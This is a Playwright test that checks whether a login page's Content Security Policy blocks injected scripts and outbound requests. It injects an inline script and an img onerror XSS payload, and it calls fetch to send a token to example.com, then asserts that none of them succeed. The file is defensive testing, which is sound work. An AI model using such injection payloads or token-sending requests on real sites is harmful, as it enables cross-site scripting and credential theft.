import { expect, test } from '@playwright/test';

test('Eingeschleuster Code läuft nicht und fremde Server sind gesperrt', async ({ page }) => {
  await page.goto('/login');
  await expect(page.getByRole('textbox').first()).toBeVisible();
  const result = await page.evaluate(async () => {
    const w = window as unknown as { hacked?: boolean };
    const inline = document.createElement('script');
    inline.textContent = 'window.hacked = true';
    document.head.append(inline);
    const img = document.createElement('div');
    img.innerHTML = '<img src="x:" onerror="window.hacked = true">';
    document.body.append(img);
    const sent = await fetch('https://example.com/?token=x', { mode: 'no-cors' }).then(
      () => true,
      () => false,
    );
    await new Promise((r) => setTimeout(r, 200));
    return {
      hacked: w.hacked ?? false,
      sent,
      policy: !!document.querySelector('meta[http-equiv="Content-Security-Policy"]'),
    };
  });
  expect(result).toEqual({ hacked: false, sent: false, policy: true });
});
